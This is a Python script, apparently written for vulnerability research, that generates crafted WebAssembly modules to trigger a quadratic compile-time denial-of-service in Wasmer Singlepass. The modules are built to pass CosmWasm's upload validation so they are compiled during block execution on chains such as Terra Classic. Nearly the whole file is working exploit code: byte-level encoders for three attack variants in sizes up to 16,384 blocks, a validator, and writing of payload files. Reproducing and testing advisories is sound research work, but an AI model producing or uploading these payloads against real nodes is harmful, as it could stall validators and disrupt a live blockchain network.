#!/usr/bin/env python3
"""Generate trigger / baseline Wasm modules for H-FD-01 (Wasmer Singlepass
compile-time DoS, GHSA-w8cf-q8hp-4933) — PURE BINARY ENCODING, no execution.

Mechanism (Terra Classic proposal, verified via search 8 Dec 2026):
wasmer-compiler-singlepass <=7.5.0 copies the ENTIRE operand stack every time
it compiles a non-final `End` instruction (codegen.rs, Operator::End arm).
A small, valid Wasm module with a deep operand stack + many nested or
sequential blocks makes compile cost grow quadratically. CosmWasm compiles
uploaded code with Singlepass synchronously during block execution.

Module shape (must pass cosmwasm-vm validation on MsgStoreCode):
  - memory (min 1 page) exported as "memory"
  - stub functions exported as "instantiate", "execute", "query",
    "interface_version_8" (empty bodies, type () -> ())
  - ONE trigger function (unexported, still compiled at store time) whose body
    pushes D i32 constants, then N blocks, then drops the D values.

Variants (all keep the D outer values live across every block End):
  A: sequential EMPTY blocks:   block end  x N
  B: NESTED empty blocks:        block x N ... end x N
  C: sequential blocks with an inner const+drop: block { i32.const 1; drop } end x N

Sizes: S (D=256, N=256), M (D=1024, N=4096), L (D=2048, N=16384).
Baseline: D=0, N=0 (empty trigger body) — a valid minimal contract.

A pure-Python structural validator is included (section parse + abstract
stack-depth simulation of the trigger body). Generation + validation only;
no Wasm is executed here. Execution happens only in GitHub Actions.
"""
import hashlib
import json
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(HERE, "modules")


def uleb(n: int) -> bytes:
    out = bytearray()
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            out.append(b | 0x80)
        else:
            out.append(b)
            return bytes(out)


def section(sid: int, payload: bytes) -> bytes:
    return bytes([sid]) + uleb(len(payload)) + payload


def vec(items: list[bytes]) -> bytes:
    return uleb(len(items)) + b"".join(items)


def name(s: str) -> bytes:
    b = s.encode()
    return uleb(len(b)) + b


def func_body(code: bytes) -> bytes:
    # no locals
    body = b"\x00" + code + b"\x0b"
    return uleb(len(body)) + body


def trigger_code(variant: str, depth: int, nblocks: int) -> bytes:
    c = bytearray()
    for _ in range(depth):
        c += b"\x41\x00"  # i32.const 0
    if variant == "A":
        for _ in range(nblocks):
            c += b"\x02\x40\x0b"  # block (void) end
    elif variant == "B":
        for _ in range(nblocks):
            c += b"\x02\x40"  # block (void), nested
        for _ in range(nblocks):
            c += b"\x0b"  # end
    elif variant == "C":
        for _ in range(nblocks):
            c += b"\x02\x40\x41\x01\x1a\x0b"  # block { i32.const 1; drop } end
    else:
        raise ValueError(variant)
    for _ in range(depth):
        c += b"\x1a"  # drop
    return bytes(c)


def build_module(variant: str, depth: int, nblocks: int) -> bytes:
    m = bytearray(b"\x00asm\x01\x00\x00\x00")
    # Type section: 1 type () -> ()
    m += section(1, vec([b"\x60\x00\x00"]))
    # Function section: 4 funcs, all type 0 (trigger + 3 stubs)
    m += section(3, vec([b"\x00", b"\x00", b"\x00", b"\x00"]))
    # Memory section: 1 memory, min 1 page
    m += section(5, vec([b"\x00\x01"]))
    # Export section: memory, instantiate, execute, query, interface_version_8
    exports = [
        name("memory") + b"\x02\x00",
        name("instantiate") + b"\x00\x01",
        name("execute") + b"\x00\x02",
        name("query") + b"\x00\x03",
        name("interface_version_8") + b"\x00\x01",
    ]
    m += section(7, vec(exports))
    # Code section
    stub = func_body(b"")
    trig = func_body(trigger_code(variant, depth, nblocks))
    m += section(10, vec([trig, stub, stub, stub]))
    return bytes(m)


# ---- minimal structural validator (parse + stack simulation) ----

def read_uleb(buf: bytes, off: int):
    result = 0
    shift = 0
    while True:
        b = buf[off]
        off += 1
        result |= (b & 0x7F) << shift
        if not (b & 0x80):
            return result, off
        shift += 7


def validate(mod: bytes, variant: str, depth: int, nblocks: int) -> dict:
    assert mod[:4] == b"\x00asm" and mod[4:8] == b"\x01\x00\x00\x00", "bad header"
    off = 8
    sections = {}
    while off < len(mod):
        sid = mod[off]
        off += 1
        size, off = read_uleb(mod, off)
        sections[sid] = mod[off:off + size]
        off += size
    assert set(sections) >= {1, 3, 5, 7, 10}, f"missing sections: {sorted(sections)}"
    # exports
    ex = sections[7]
    n, p = read_uleb(ex, 0)
    exp_names = []
    for _ in range(n):
        ln, p = read_uleb(ex, p)
        exp_names.append(ex[p:p + ln].decode())
        p += ln + 2
    for req in ("memory", "instantiate", "execute", "query"):
        assert req in exp_names, f"missing export {req}"
    # code section: 4 bodies; simulate trigger body (index 0)
    code = sections[10]
    nfunc, p = read_uleb(code, 0)
    assert nfunc == 4, f"expected 4 funcs, got {nfunc}"
    bodies = []
    for _ in range(nfunc):
        sz, p = read_uleb(code, p)
        bodies.append(code[p:p + sz])
        p += sz
    body = bodies[0]
    assert body[0] == 0, "expected 0 locals"
    instr = body[1:]
    assert instr[-1] == 0x0B, "body must end with End"
    instr = instr[:-1]
    # abstract stack simulation
    stack = 0
    ctrl = []  # stack depth at each open block
    i = 0
    ends = 0
    while i < len(instr):
        op = instr[i]
        if op == 0x41:  # i32.const <sleb>
            i += 1
            while instr[i] & 0x80:
                i += 1
            i += 1
            stack += 1
        elif op == 0x02:  # block
            assert instr[i + 1] == 0x40, "blocktype must be void"
            ctrl.append(stack)
            i += 2
        elif op == 0x0B:  # end (non-final)
            assert ctrl, "end without block"
            assert stack == ctrl.pop(), "stack mismatch at block end"
            ends += 1
            i += 1
        elif op == 0x1A:  # drop
            assert stack > 0, "drop on empty stack"
            stack -= 1
            i += 1
        else:
            raise AssertionError(f"unexpected opcode 0x{op:02x} at offset {i}")
    assert not ctrl, "unclosed blocks"
    assert stack == 0, f"final stack depth {stack} != 0"
    assert ends == nblocks, f"ends {ends} != nblocks {nblocks}"
    return {"exports": exp_names, "ends": ends, "max_stack": depth}


def main() -> int:
    os.makedirs(OUT, exist_ok=True)
    specs = [("baseline", "A", 0, 0)]
    for size, (d, n) in {"S": (256, 256), "M": (1024, 4096),
                         "L": (2048, 16384)}.items():
        for variant in ("A", "B", "C"):
            specs.append((f"{variant}-{size}", variant, d, n))
    manifest = []
    for name_, variant, depth, nblocks in specs:
        mod = build_module(variant, depth, nblocks)
        info = validate(mod, variant, depth, nblocks)
        fn = f"{name_}.wasm"
        path = os.path.join(OUT, fn)
        with open(path, "wb") as f:
            f.write(mod)
        manifest.append({
            "file": fn, "variant": variant, "depth": depth, "nblocks": nblocks,
            "bytes": len(mod), "sha256": hashlib.sha256(mod).hexdigest(),
            "validated": True, "exports": info["exports"],
        })
        print(f"{fn}: {len(mod)} bytes sha256={manifest[-1]['sha256'][:16]}... "
              f"D={depth} N={nblocks} ends={info['ends']} OK")
    with open(os.path.join(OUT, "manifest.json"), "w") as f:
        json.dump(manifest, f, indent=2)
    print(f"wrote {len(manifest)} modules + manifest.json")
    return 0


if __name__ == "__main__":
    sys.exit(main())
